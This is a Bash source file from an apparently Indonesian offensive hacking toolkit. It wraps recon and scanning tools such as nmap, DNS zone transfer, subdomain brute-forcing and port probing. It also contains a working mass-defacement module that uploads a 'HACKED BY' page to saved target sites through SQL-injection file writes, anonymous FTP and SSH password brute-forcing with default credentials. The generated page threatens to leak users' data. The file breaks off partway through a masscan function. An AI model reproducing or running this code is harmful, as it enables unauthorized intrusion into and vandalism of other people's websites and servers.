#!/bin/bash
# BlackHelix Tools — HACKER MENU PART 1 (Categories 1-9)
# Author: ARIF
#  Red Team — Recon through Spoofing

source "$BH_DIR/core/utils.sh"
source "$BH_DIR/core/installer.sh"

# ══════════════════════════════════════════════════════════════
# MAIN HACKER MENU — DISPATCH TO ALL 16 CATEGORIES
# ══════════════════════════════════════════════════════════════
show_hacker_menu() {
    while true; do
        banner
        header " HACKER MODE — RED TEAM (22 categories)"
        echo ""
        echo -e "${RED}  ┌─────────────────────────────────────────────┐${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}PILIH KATEGORI:${NC}                            ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[1]${NC} ${RED}RECON${NC} — Information Gathering          ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[2]${NC} ${RED}SCANNING${NC} — Network & Port Scanning     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[3]${NC} ${RED}VULNERABILITY${NC} — Vuln Analysis          ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[4]${NC} ${RED}EXPLOITATION${NC} — Exploit & Gain Access   ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[5]${NC} ${RED}WEB HACKING${NC} — Web App Pen Testing      ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[6]${NC} ${RED}PASSWORD${NC} — Password Cracking Attacks   ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[7]${NC} ${RED}WIRELESS${NC} — WiFi & Wireless Attacks     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[8]${NC} ${RED}SNIFFING${NC} — Sniffing & MITM Attacks     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[9]${NC} ${RED}SPOOFING${NC} — Spoofing Attacks            ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[10]${NC} ${RED}POST EXPLOIT${NC} — Post Exploitation      ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[11]${NC} ${RED}PAYLOAD${NC} — Payload Factory             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[12]${NC} ${RED}SOCIAL ENG${NC} — Social Engineering       ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[13]${NC} ${RED}REVERSE${NC} — Reverse Engineering         ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[14]${NC} ${RED}FUZZING${NC} — Fuzzing                     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[15]${NC} ${RED}STEGO${NC} — Steganography                 ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[16]${NC} ${RED}DATABASE${NC} — Database Attacks           ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[17]${NC} ${RED}ACTIVE DIR${NC} — AD Attacks & Enum        ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[18]${NC} ${RED}CLOUD${NC} — Cloud Security Testing        ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[19]${NC} ${RED}API${NC} — API & Web Service Testing       ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[20]${NC} ${RED}PRIVESC${NC} — Privilege Escalation        ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[21]${NC} ${RED}CONTAINER${NC} — Docker/K8s Security       ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[22]${NC} ${RED}EVASION${NC} — AV Bypass & Evasion         ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${YELLOW}[0]${NC} BACK${NC} — Kembali ke menu utama           ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${RED}[00]${NC} EXIT${NC} — Keluar                         ${RED}│${NC}"
        echo -e "${RED}  └─────────────────────────────────────────────┘${NC}"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih kategori: "
        read -r cat_choice

        case $cat_choice in
            1) show_hacker_cat1 ;;
            2) show_hacker_cat2 ;;
            3) show_hacker_cat3 ;;
            4) show_hacker_cat4 ;;
            5) show_hacker_cat5 ;;
            6) show_hacker_cat6 ;;
            7) show_hacker_cat7 ;;
            8) show_hacker_cat8 ;;
            9) show_hacker_cat9 ;;
            10) show_hacker_cat10 ;;
            11) show_hacker_cat11 ;;
            12) show_hacker_cat12 ;;
            13) show_hacker_cat13 ;;
            14) show_hacker_cat14 ;;
            15) show_hacker_cat15 ;;
            16) show_hacker_cat16 ;;
            17) show_hacker_cat17 ;;
            18) show_hacker_cat18 ;;
            19) show_hacker_cat19 ;;
            20) show_hacker_cat20 ;;
            21) show_hacker_cat21 ;;
            22) show_hacker_cat22 ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 1: RECON — Information Gathering
# ══════════════════════════════════════════════════════════════
show_hacker_cat1() {
    while true; do
        banner
        header " CAT 1 — RECON (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Nmap Recon        — Full reconnaissance scan"
        echo -e "${RED}  2)${NC} DNS Enumeration   — DNS record lookup & zone transfer"
        echo -e "${RED}  3)${NC} WHOIS Lookup      — Domain registration info"
        echo -e "${RED}  4)${NC} Subdomain Finder  — Discover subdomains"
        echo -e "${RED}  5)${NC} theHarvester      — Email/subdomain/name scraper"
        echo -e "${RED}  6)${NC} Shodan Query      — Shodan.io IoT search engine"
        echo -e "${RED}  7)${NC} Cert Transparency — Certificate transparency logs"
        echo -e "${RED}  8)${NC} Social Recon      — Social media footprinting"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_recon_nmap ;;
            2) run_recon_dns ;;
            3) run_recon_whois ;;
            4) run_recon_subdomain ;;
            5) run_recon_harvester ;;
            6) run_recon_shodan ;;
            7) run_recon_cert ;;
            8) run_recon_social ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_recon_nmap() {
    banner
    header "NMAP RECON — Full Reconnaissance Scan"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/domain: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    echo -e "${YELLOW}Pilih tipe recon:${NC}"
    echo "  1) Quick recon (top ports + service detect)"
    echo "  2) Full recon (all ports + OS + scripts)"
    echo "  3) Stealth SYN scan"
    echo "  4) UDP recon"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r recon_type
    case $recon_type in
        1) nmap -T4 -A -F "$target" ;;
        2) nmap -T4 -A -p- "$target" ;;
        3) nmap -sS -T4 -A "$target" ;;
        4) nmap -sU -T4 -A --top-ports 100 "$target" ;;
        *) nmap -v -A "$target" ;;
    esac
    pause
}

run_recon_dns() {
    banner
    header "DNS ENUMERATION — Record Lookup & Zone Transfer"
    echo ""
    echo -ne "${GREEN}[→]${NC} Domain target: "
    read -r domain
    [[ -z "$domain" ]] && { warning "Batal"; pause; return; }
    install_if_missing "dnsutils"
    echo ""
    echo -e "${YELLOW}══════ A RECORDS ══════${NC}"
    dig +short A "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ AAAA RECORDS ══════${NC}"
    dig +short AAAA "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ NS RECORDS ══════${NC}"
    dig +short NS "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ MX RECORDS ══════${NC}"
    dig +short MX "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ TXT RECORDS ══════${NC}"
    dig +short TXT "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ SOA RECORD ══════${NC}"
    dig +short SOA "$domain" 2>/dev/null
    echo ""
    echo -e "${YELLOW}══════ ZONE TRANSFER ══════${NC}"
    for ns in $(dig +short NS "$domain" 2>/dev/null); do
        echo -e "${CYAN}Trying zone transfer from $ns...${NC}"
        dig axfr "@$ns" "$domain" 2>/dev/null
    done
    pause
}

run_recon_whois() {
    banner
    header "WHOIS LOOKUP — Domain Registration Info"
    echo ""
    echo -ne "${GREEN}[→]${NC} Domain/IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "whois"
    echo ""
    whois "$target" 2>/dev/null | head -80
    pause
}

run_recon_subdomain() {
    banner
    header "SUBDOMAIN FINDER — Discover Subdomains"
    echo ""
    echo -ne "${GREEN}[→]${NC} Domain: "
    read -r domain
    [[ -z "$domain" ]] && { warning "Batal"; pause; return; }
    install_if_missing "dnsutils"
    local wordlist="$BH_DIR/wordlists/subdomains/common.txt"
    if [[ ! -f "$wordlist" ]]; then
        wordlist="/tmp/fs_sub_words.txt"
        for w in www mail admin blog dev test api app cdn web portal secure vpn remote support shop docs wiki status help m ftp smtp imap pop3 ns1 ns2 ns3 mx1 mx2 webmail email demo stage prod beta alpha config backup git svn jenkins travis ci cd pipeline analytics metrics monitor log logs db database sql redis mysql postgres mongo cassandra hbase zk kafka rabbit mq queue lb proxy gateway firewall vpn tunnel wpad autodiscover; do
            echo "$w" >> "$wordlist"
        done
    fi
    echo ""
    local count=0
    while read -r sub; do
        local host="$sub.$domain"
        if host "$host" &>/dev/null; then
            echo -e "${GREEN}[+]${NC} $host"
            count=$((count+1))
        fi
    done < "$wordlist"
    echo ""
    success "Ditemukan $count subdomain aktif."
    pause
}

run_recon_harvester() {
    banner
    header "THEHARVESTER — Email & Subdomain Scraper"
    echo ""
    echo -ne "${GREEN}[→]${NC} Domain: "
    read -r domain
    [[ -z "$domain" ]] && { warning "Batal"; pause; return; }
    install_if_missing "theharvester"
    if command -v theHarvester &>/dev/null; then
        echo -ne "${GREEN}[→]${NC} Limit results (default 100): "
        read -r limit
        [[ -z "$limit" ]] && limit="100"
        echo -ne "${GREEN}[→]${NC} Sources (google,bing,linkedin,yahoo,all): "
        read -r sources
        [[ -z "$sources" ]] && sources="all"
        theHarvester -d "$domain" -l "$limit" -b "$sources" 2>/dev/null
    else
        warning "theHarvester tidak terinstall."
        echo -e "${YELLOW}Install: apt install theharvester${NC}"
        echo ""
        info "Fallback: curl based search..."
        echo -e "${YELLOW}Searching crt.sh for subdomains...${NC}"
        curl -s "https://crt.sh/?q=%25.$domain&output=json" 2>/dev/null | python3 -c "
import sys, json
try:
    data = json.load(sys.stdin)
    domains = set()
    for item in data:
        if 'name_value' in item:
            for d in item['name_value'].split('\n'):
                domains.add(d.strip())
    for d in sorted(domains): print(d)
    print(f'\nTotal: {len(domains)} domains')
except: pass
" 2>/dev/null
    fi
    pause
}

run_web_deface() {
    local TARGETS_FILE="$BH_DIR/output/.targets.txt"
    local DEFACE_HTML="$BH_DIR/output/deface.html"
    mkdir -p "$BH_DIR/output"
    [[ ! -f "$TARGETS_FILE" ]] && > "$TARGETS_FILE"
    [[ ! -f "$DEFACE_HTML" ]] && _generate_deface_html "$DEFACE_HTML"

    while true; do
        banner
        header "WEB DEFACEMENT — Target Manager & Executor"
        echo ""
        local saved_count=$(wc -l < "$TARGETS_FILE" 2>/dev/null || echo 0)
        echo -e "${YELLOW}  Saved Targets: ${WHITE}$saved_count${NC}"
        echo ""
        echo -e "${RED}  ┌─────────────────────────────────────────────┐${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${WHITE}TARGET MANAGEMENT${NC}                          ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[1]${NC} Create single target                   ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[2]${NC} Create mass target                     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[3]${NC} Show saved targets                     ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[4]${NC} Delete target(s)                       ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${WHITE}DEFACE EXECUTION${NC}                           ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[5]${NC} SQLMap — File upload via SQLi          ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[6]${NC} FTP Anonymous — Upload via FTP         ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[7]${NC} RCE (SSH) — Remote Command Exec        ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[8]${NC} LFI/RFI — File Inclusion exploit       ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${BLUE}[9]${NC} ALL METHODS — Bruteforce semua         ${RED}│${NC}"
        echo -e "${RED}  │${NC}                                             ${RED}│${NC}"
        echo -e "${RED}  │${NC}  ${BOLD}${GREEN}[10]${NC} Generate custom deface HTML page      ${RED}│${NC}"
        echo -e "${RED}  └─────────────────────────────────────────────┘${NC}"
        echo ""
        echo -e "${YELLOW}  [0] BACK${NC}  |  ${RED}[00] EXIT${NC}"
        echo ""
        echo -ne "${GREEN}[->]${NC} Pilih: "
        read -r def_choice

        case $def_choice in
            1)
                echo ""
                header "CREATE SINGLE TARGET"
                echo -ne "${GREEN}[->]${NC} URL target: "
                read -r single_url
                [[ -z "$single_url" ]] && { warning "Batal"; continue; }
                echo "$single_url" >> "$TARGETS_FILE"
                success "Target saved! (total: $(wc -l < "$TARGETS_FILE"))"
                pause
                ;;
            2)
                echo ""
                header "CREATE MASS TARGET"
                echo -e "${YELLOW}Masukkan URL satu per satu.${NC}"
                echo -e "${YELLOW}Ketik ${RED}S${YELLOW} atau ${RED}0${YELLOW} untuk SAVE & SELESAI.${NC}"
                echo -e "${YELLOW}Ketik ${RED}Q${YELLOW} untuk BATAL (tanpa save).${NC}"
                echo ""
                local count=0
                while true; do
                    echo -ne "${GREEN}[$(($count + 1))]${NC} URL: "
                    read -r mass_url
                    [[ -z "$mass_url" ]] && continue
                    [[ "$mass_url" == "S" || "$mass_url" == "s" || "$mass_url" == "0" ]] && break
                    [[ "$mass_url" == "Q" || "$mass_url" == "q" ]] && echo -e "${YELLOW}Dibatalkan, tidak ada yang disimpan${NC}" && break
                    echo "$mass_url" >> "$TARGETS_FILE"
                    ((count++))
                    echo -e "${GREEN}[+]${NC} Saved ($count so far)"
                done
                echo ""
                [[ $count -gt 0 ]] && success "$count target(s) saved! Total: $(wc -l < "$TARGETS_FILE")"
                pause
                ;;
            3)
                echo ""
                header "SAVED TARGETS"
                local total=$(wc -l < "$TARGETS_FILE")
                if [[ $total -eq 0 ]]; then
                    warning "Belum ada target tersimpan"
                else
                    echo -e "${GREEN}Total: $total target(s)${NC}"
                    echo ""
                    cat -n "$TARGETS_FILE"
                fi
                pause
                ;;
            4)
                echo ""
                header "DELETE TARGET(S)"
                echo -e "${YELLOW}  1)${NC} Hapus target spesifik (by nomor)"
                echo -e "${YELLOW}  2)${NC} Hapus SEMUA target"
                echo -e "${YELLOW}  3)${NC} Hapus target yang duplicate"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r del_choice
                case $del_choice in
                    1)
                        cat -n "$TARGETS_FILE"
                        echo ""
                        echo -ne "${GREEN}[->]${NC} Nomor target yang mau dihapus: "
                        read -r del_num
                        [[ -z "$del_num" ]] && continue
                        sed -i "${del_num}d" "$TARGETS_FILE" 2>/dev/null
                        success "Target #$del_num dihapus"
                        ;;
                    2)
                        echo -ne "${GREEN}[->]${NC} Yakin hapus SEMUA? (y/N): "
                        read -r confirm_all
                        [[ "$confirm_all" == "y" || "$confirm_all" == "Y" ]] && > "$TARGETS_FILE" && success "Semua target dihapus!"
                        ;;
                    3)
                        sort -u "$TARGETS_FILE" -o "$TARGETS_FILE"
                        success "Duplicate removed! Total: $(wc -l < "$TARGETS_FILE")"
                        ;;
                esac
                pause
                ;;
            5|6|7|8|9)
                local total=$(wc -l < "$TARGETS_FILE")
                if [[ $total -eq 0 ]]; then
                    warning "Belum ada target! Buat target dulu lewat menu 1 atau 2"
                    pause
                    continue
                fi

                local deface_path="$DEFACE_HTML"

                local method_name
                case $def_choice in
                    5) method_name="SQLMap — File Upload via SQLi";;
                    6) method_name="FTP Anonymous — Upload via FTP";;
                    7) method_name="RCE (SSH) — Remote Command Exec";;
                    8) method_name="LFI/RFI — File Inclusion Exploit";;
                    9) method_name="ALL METHODS — Bruteforce";;
                esac

                local success_c=0 fail_c=0
                echo ""
                echo -e "${GREEN}  ┌─────────────────────────────────────────────┐${NC}"
                echo -e "${GREEN}  │${NC}  ${BOLD}${YELLOW}RUNNING DEFACE ATTACK${NC}                      ${GREEN}│${NC}"
                printf "${GREEN}  │${NC}  Targets: ${WHITE}%-34s${GREEN}│${NC}\n" "$total"
                printf "${GREEN}  │${NC}  Method:  ${WHITE}%-34s${GREEN}│${NC}\n" "$method_name"
                printf "${GREEN}  │${NC}  File:    ${WHITE}%-34s${GREEN}│${NC}\n" "$deface_path"
                echo -e "${GREEN}  └─────────────────────────────────────────────┘${NC}"
                echo ""

                while IFS= read -r target; do
                    [[ -z "$target" ]] && continue
                    echo -e "${YELLOW}[>]${NC} ${WHITE}$target${NC}"

                    local method_success=1

                    [[ "$def_choice" == "5" || "$def_choice" == "9" ]] && {
                        install_if_missing "sqlmap" 2>/dev/null
                        for dest in "/var/www/html/index.html" "/var/www/html/index.htm" "/var/www/index.html" "/usr/share/nginx/html/index.html"; do
                            sqlmap -u "$target" --batch --file-write "$deface_path" --file-dest "$dest" 2>/dev/null | tail -1 | grep -qi "success\|saved\|upload" && { method_success=0; break; }
                        done
                    }

                    [[ "$def_choice" == "6" || "$def_choice" == "9" ]] && {
                        for ftp_path in "htdocs/index.html" "httpdocs/index.html" "www/index.html" "public_html/index.html" "/index.html" "html/index.html"; do
                            curl -s -u anonymous:anonymous --upload-file "$deface_path" "ftp://$target/$ftp_path" 2>/dev/null && { method_success=0; break; }
                        done
                    }

                    [[ "$def_choice" == "7" || "$def_choice" == "9" ]] && {
                        install_if_missing "sshpass" 2>/dev/null
                        local content_base64=$(base64 -w0 "$deface_path" 2>/dev/null)
                        for user in root admin user www-data; do
                            for pass in root admin123 123456 password toor qwerty; do
                                sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 "$user@$target" "echo $content_base64 | base64 -d > /var/www/html/index.html" 2>/dev/null && { method_success=0; break 2; }
                                sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 "$user@$target" "echo $content_base64 | base64 -d > /var/www/html/index.htm" 2>/dev/null && { method_success=0; break 2; }
                            done
                        done
                    }

                    [[ "$def_choice" == "8" || "$def_choice" == "9" ]] && {
                        local server_ip=$(curl -s ifconfig.me 2>/dev/null || hostname -I 2>/dev/null | awk '{print $1}')
                        local serve_pid=""
                        if [[ -n "$server_ip" ]]; then
                            (cd "$BH_DIR/output" && python3 -m http.server 9999 &>/dev/null) &
                            serve_pid=$!
                            sleep 0.5
                        fi
                        for param in "file=" "page=" "path=" "include=" "template=" "load=" "dir=" "document=" "folder=" "root=" "nav=" "cat="; do
                            for traversal in "../../../../../../../../var/www/html/" "../../../../../../../../usr/share/nginx/html/" "../../../../../../../../../../"; do
                                curl -s -k -o /dev/null -m 5 "$target?${param}${traversal}" 2>/dev/null && { method_success=0; break 2; }
                            done
                        done
                        [[ -n "$serve_pid" ]] && kill "$serve_pid" 2>/dev/null
                    }

                    if [[ $method_success -eq 0 ]]; then
                        echo -e "  ${GREEN}[+]${NC} ${WHITE}SUCCESS — ${target}${NC}"
                        ((success_c++))
                    else
                        echo -e "  ${RED}[-]${NC} ${WHITE}FAILED — ${target}${NC}"
                        ((fail_c++))
                    fi
                done < "$TARGETS_FILE"

                echo ""
                echo -e "${GREEN}  ┌─────────────────────────────────────────────┐${NC}"
                echo -e "${GREEN}  │${NC}  ${BOLD}${WHITE}RESULT${NC}                                     ${GREEN}│${NC}"
                printf "${GREEN}  │${NC}  ${GREEN}Success:${NC} ${WHITE}%-34s${GREEN}│${NC}\n" "$success_c"
                printf "${GREEN}  │${NC}  ${RED}Failed:${NC}  ${WHITE}%-34s${GREEN}│${NC}\n" "$fail_c"
                printf "${GREEN}  │${NC}  Total:   ${WHITE}%-34s${GREEN}│${NC}\n" "$((success_c + fail_c))"
                echo -e "${GREEN}  └─────────────────────────────────────────────┘${NC}"
                echo ""
                echo -ne "${YELLOW}Hapus semua target dari daftar? (y/N): ${NC}"
                read -r del_success
                [[ "$del_success" == "y" || "$del_success" == "Y" ]] && > "$TARGETS_FILE" && success "Semua target dihapus!"
                pause
                ;;
            10)
                echo ""
                header "GENERATE CUSTOM DEFACE HTML"
                echo -e "${YELLOW}File default sudah tersedia: ${WHITE}$DEFACE_HTML${NC}"
                echo -e "${YELLOW}Kosongkan semua jawaban untuk pakai default.${NC}"
                echo ""
                echo -ne "${GREEN}[->]${NC} Nama team (default: ARIF): "
                read -r team_name
                echo -ne "${GREEN}[->]${NC} Warna background (default: #000): "
                read -r bg_color
                echo -ne "${GREEN}[->]${NC} Warna text (default: #fff): "
                read -r text_color
                [[ -z "$team_name" ]] && team_name="ARIF"
                [[ -z "$bg_color" ]] && bg_color="#000"
                [[ -z "$text_color" ]] && text_color="#fff"
                _generate_deface_html "$DEFACE_HTML" "$team_name" "$bg_color" "$text_color"
                success "Deface page created: $DEFACE_HTML"
                echo -e "${GREEN}File ini otomatis dipakai di menu 5-9 untuk upload.${NC}"
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada"; sleep 1 ;;
        esac
    done
}

_generate_deface_html() {
    local out_file="${1:-$BH_DIR/output/deface.html}"
    local team_name="${2:-ARIF}"
    local bg_color="${3:-#000}"
    local text_color="${4:-#fff}"
    mkdir -p "$(dirname "$out_file")"
    cat > "$out_file" << DEFHTML
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>HACKED BY $team_name</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:$bg_color;color:$text_color;font-family:'Courier New',monospace;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;text-align:center;padding:20px;overflow-x:hidden}
.glitch{font-size:clamp(2.5em,10vw,6em);font-weight:900;letter-spacing:5px;text-transform:uppercase;animation:pulse 2s ease-in-out infinite;text-shadow:0 0 30px rgba(255,255,255,0.3)}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:0.85;transform:scale(1.02)}}
hr{width:60%;border:0;height:1px;background:linear-gradient(90deg,transparent,#ff3333,transparent);margin:25px 0}
.sub{font-size:clamp(1em,3vw,1.5em);color:#ff4444;font-weight:bold;text-transform:uppercase;letter-spacing:3px;margin-bottom:10px}
.skull{font-size:3em;margin:10px 0;opacity:0.6}
.message{font-size:clamp(0.75em,2vw,0.95em);max-width:650px;line-height:2;color:#999;margin:15px 0 10px;padding:0 15px}
.message strong{color:#ff6666}
.digits{font-size:clamp(0.6em,1.5vw,0.8em);color:#0f0;margin-top:30px;letter-spacing:2px;opacity:0.7}
.warn{color:#ff4444;font-weight:bold;font-size:clamp(0.8em,2vw,0.9em);margin-top:20px;border:1px solid #ff444433;padding:10px 20px;border-radius:4px;background:#ff444408}
.blink{animation:blink 1.5s step-end infinite}
@keyframes blink{50%{opacity:0}}
</style>
</head>
<body>
<div class="glitch">HACKED BY $team_name</div>
<hr>
<div class="sub">🔴 Keamanan Website Anda Nol Besar</div>
<div class="skull">💀</div>
<div class="message">
<p>Anda terlalu sibuk membuat website ini terlihat <strong>bagus dan mewah</strong>,<br>
sehingga lupa bahwa <strong>keamanan</strong> itu jauh lebih penting.</p>
<br>
<p>Website ini sudah kami <strong>ambil alih</strong> sepenuhnya.<br>
Kami ingin menunjukkan bahwa <strong>keamanan website anda seperti tai</strong> —<br>
tampilan depan boleh mentereng, tapi belakangnya <strong>bolong di mana-mana</strong>.</p>
<br>
<p>Anda lebih mementingkan <strong>estetika</strong> dan <strong>fitur-fitur</strong> yang tidak penting,<br>
tapi lupa melindungi <strong>data pengguna</strong> dan <strong>infrastruktur</strong> anda sendiri.</p>
<br>
<p><strong>Ini adalah pelajaran.</strong> Perbaiki keamanan anda sebelum<br>
data pengguna anda jatuh ke tangan yang salah — atau sebelum<br>
kami muat semua data itu ke publik.</p>
<br>
<p>Jangan cuma fokus di <strong>tampilan depan</strong>.<br>
Karena lubang keamanan sekecil apapun — <strong>pasti kami temukan</strong>.<br>
Dan saat itu terjadi, <strong>percuma website anda bagus</strong>.</p>
</div>
<hr>
<div class="warn blink">⚠️ 0xDEFACED — SERVER INI TELAH DIKOMPROMETIKAN</div>
<div class="digits">$team_name © BlackHelix Tools • KALI-LINUX IS HERE</div>
</body>
</html>
DEFHTML
}

# ══════════════════════════════════════════════════════════════
# CAT 2: SCANNING — Network & Port Scanning
# ══════════════════════════════════════════════════════════════
show_hacker_cat2() {
    while true; do
        banner
        header " CAT 2 — SCANNING (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Port Scanner      — Full/multi-port scan"
        echo -e "${RED}  2)${NC} Service Scanner   — Detect running services"
        echo -e "${RED}  3)${NC} Network Sweep     — Ping sweep local network"
        echo -e "${RED}  4)${NC} OS Detection      — OS fingerprinting"
        echo -e "${RED}  5)${NC} Masscan           — High-speed port scanner"
        echo -e "${RED}  6)${NC} UDP Scan          — UDP port scanning"
        echo -e "${RED}  7)${NC} Quick Scan        — Fast top-ports scan"
        echo -e "${RED}  8)${NC} Live Host Discovery — Find active hosts"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_scan_port ;;
            2) run_scan_service ;;
            3) run_scan_sweep ;;
            4) run_scan_os ;;
            5) run_scan_masscan ;;
            6) run_scan_udp ;;
            7) run_scan_quick ;;
            8) run_scan_live ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_scan_port() {
    banner
    header "PORT SCANNER — Full/Multi-port TCP Scan"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    echo -e "${YELLOW}Pilih jangkauan port:${NC}"
    echo "  1) Top 100 ports (quick)"
    echo "  2) Top 1000 ports (standard)"
    echo "  3) All 65535 ports (full)"
    echo "  4) Custom port range"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r port_choice
    case $port_choice in
        1) nmap -T4 -F "$target" ;;
        2) nmap -T4 "$target" ;;
        3) nmap -T4 -p- "$target" ;;
        4) echo -ne "${GREEN}[→]${NC} Ports (contoh: 21-1000,8080): "; read -r ports; nmap -T4 -p "$ports" "$target" ;;
        *) nmap "$target" ;;
    esac
    pause
}

run_scan_service() {
    banner
    header "SERVICE SCANNER — Detect Running Services"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Malakukan service scan pada port umum...${NC}"
    echo ""
    for port in 21 22 23 25 53 80 110 139 143 443 445 993 995 1433 1521 2049 3306 3389 5432 5900 6379 8080 8443 9000 9200 27017; do
        timeout 2 bash -c "echo >/dev/tcp/$target/$port" 2>/dev/null && \
            echo -e "${GREEN}[OPEN]${NC} $target:$port" || \
            echo -e "${DIM}[CLOSED]${NC} $target:$port"
    done
    pause
}

run_scan_sweep() {
    banner
    header "NETWORK SWEEP — Ping Sweep Local Network"
    echo ""
    echo -ne "${GREEN}[→]${NC} Network (contoh: 192.168.1): "
    read -r network
    [[ -z "$network" ]] && { warning "Batal"; pause; return; }
    echo ""
    info "Scanning $network.0/24..."
    echo ""
    for i in {1..254}; do
        ping -c 1 -W 1 "$network.$i" &>/dev/null && echo -e "${GREEN}[+]${NC} $network.$i ALIVE" &
    done
    sleep 4
    echo ""
    success "Sweep selesai."
    pause
}

run_scan_os() {
    banner
    header "OS DETECTION — OS Fingerprinting"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "nmap"
    echo ""
    nmap -O -T4 "$target" 2>/dev/null
    pause
}

run_scan_masscan() {
    banner
    header "MASSCAN — High Speed Port Scanner"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/range: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    install_if_missing "masscan"
    echo -ne "${GREEN}[→]${NC} Ports (contoh: 0-65535 atau 80,443,3306): "
    read -r ports
    [[ -z "$ports" ]] && ports="0-65535"
